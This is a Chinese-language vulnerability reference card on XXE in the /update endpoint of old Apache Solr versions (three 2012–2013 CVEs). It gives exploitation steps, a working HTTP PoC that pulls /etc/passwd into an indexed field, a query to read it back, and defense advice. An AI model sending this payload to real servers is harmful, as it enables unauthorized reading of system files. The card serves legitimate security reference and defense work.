---
id: web-java-component-solr-update-xml-xxe-old-version
title: Apache Solr 1.3–4.x 的 /update XXE：POST XML 用 <!DOCTYPE x [<!ENTITY xx SYSTEM "/etc/passwd">]> 把本地文件读进文档字段（CVE-2012-6612/CVE-2013-6407/CVE-2013-6408）
type: scenario
domain: web
path: web/java/component
technique: solr-old-update-xml-xxe
tags:
- solr
- java
- xxe
- file-read
- cve-2012-6612
- cve-2013-6407
- cve-2013-6408
cve:
- CVE-2012-6612
- CVE-2013-6407
- CVE-2013-6408
severity: high
confidence: medium
status: verified
created: '2026-12-15'
updated: '2026-12-15'
affected_versions: Solr 1.3 - 4.1 或 4.3.1（原文）
verification:
  verified_by: verifier-V1283
  verified_at: '2026-12-15T03:50:50+08:00'
  notes: 已对照 content.md 核对：/update POST application/xml 含 DOCTYPE/ENTITY xx SYSTEM /etc/passwd 的 PoC 与原文逐字一致；受影响版本按原文『1.3 - 4.1 或 4.3.1』，CVE-2012-6612/CVE-2013-6407/CVE-2013-6408 一致；原文仅给此 PoC，未本机复现。
url: /docs/web/java/component/web-java-component-solr-update-xml-xxe-old-version/
draft: false
kb_aliases:
- Solr /update XXE
- Solr XXE 读文件
- CVE-2012-6612
- CVE-2013-6407
- CVE-2013-6408
- Solr update 外部实体
- Solr 1.3-4.1 XXE
---

## 一句话结论

老版本 Apache Solr（1.3–4.1 或 4.3.1）的 `/update` 端点解析提交的 XML 时未禁用外部实体：POST 一个带 `<!DOCTYPE x [<!ENTITY xx SYSTEM "/etc/passwd">]>` 的 `<add><doc><field name="id">&xx;</field></doc></add>`，实体引用的本地文件内容就会进入索引文档（可回显读文件），构成 XXE。

## 原理

- `/update` 接收 `Content-Type: application/xml` 的 Solr XML 更新文档（`<add><doc><field .../></doc></add>`）。
- 旧版本用未关闭 DTD/外部实体的 XML 解析器解析该文档；`<!ENTITY xx SYSTEM "/etc/passwd">` 定义了一个引用本地文件的外部实体，`&xx;` 展开即把文件内容插进字段值。
- 提交的文档（及其字段值）可通过搜索/查询读回，或直接看 update 的响应，从而把文件内容带出来。
- 原文：遇到老版本 Solr 时，`/update` 非常有可能易受 XXE 攻击；受影响版本为 1.3 - 4.1 或 4.3.1（CVE-2012-6612、CVE-2013-6407、CVE-2013-6408）。

## 触发条件

- Solr 版本在 1.3–4.1 或 4.3.1（原文区间）。
- `/solr/<core>/update` 可达、可 POST application/xml（默认无鉴权）。
- 解析器未禁用 DOCTYPE/外部实体（该旧版本默认如此）。

## 利用步骤

1. 确认目标 Solr 版本落在受影响区间（1.3–4.1 或 4.3.1）。
2. 向 `/update` POST 带外部实体的 XML（把 `SYSTEM` 指向要读的文件）。
3. 在文档字段值/搜索响应里读回文件内容（或看 update 错误回显）。
4. 也可用该 XXE 做 SSRF/OOB（外部 DTD/实体指向攻击者）。

## PoC

```http
POST /solr/db/update HTTP/1.1
Host: 127.0.0.1:8983
Content-Type: application/xml
Content-Length: 136

<!DOCTYPE x [<!ENTITY xx SYSTEM "/etc/passwd">]>
<add>
  <doc>
    <field name="id">&xx;</field>
  </doc>
  <doc>
  </doc>
</add>
```

```text
# 读取字段内容（查看写入的 id 字段）
GET /solr/db/select?q=id:*&fl=id&wt=json
```

原文未给更多细节；未在本机复现。

## 变体与关联

- 同 Solr 1.3–4.x 另一历史漏洞（XSLT 路径穿越 RCE）：[[web-java-component-solr-cve-2013-6397-xslt-path-traversal-rce]]。
- 其它 Solr XXE/文件读取：[[web-java-component-solr-dataimport-dataconfig-xxe-ftp-oob]]、[[web-java-component-solr-dumprequesthandler-file-read]]、[[web-java-component-solr-remote-streaming-debug-dump-file-read]]。
- 现代版本 Solr 的 XXE 入口一般走 DataImportHandler 等（见上关联卡）。

## 检测与防御

- 升级 Solr 到修复版本；禁用 DTD/外部实体（`disallow-doctype-decl`）。
- 限制 `/update` 访问（鉴权/仅业务）。
- 监控 /update XML 中出现 `DOCTYPE`、`ENTITY`、`SYSTEM`。
